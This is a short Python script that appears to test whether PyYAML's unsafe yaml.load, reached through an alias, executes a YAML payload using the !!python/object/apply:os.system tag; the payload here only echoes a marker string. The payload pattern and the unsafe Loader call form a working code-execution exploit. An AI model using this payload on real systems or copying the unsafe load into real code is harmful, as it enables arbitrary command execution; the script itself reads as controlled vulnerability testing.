import yaml


print("Starting controlled alias + PyYAML test...")

print("PyYAML version:", yaml.__version__)

payload = """
!!python/object/apply:os.system ["echo RUNTIME_VULNERABLE_BEHAVIOR_CONFIRMED"]
"""

print("Creating alias: load = yaml.load")

load = yaml.load

print("ALIAS_CREATED: load -> yaml.load")

print("\nCalling aliased yaml.load...")

result = load(payload, Loader=yaml.Loader)

print("\nRUNTIME_REACHED: alias -> yaml.load")
print("yaml.load returned:", result)
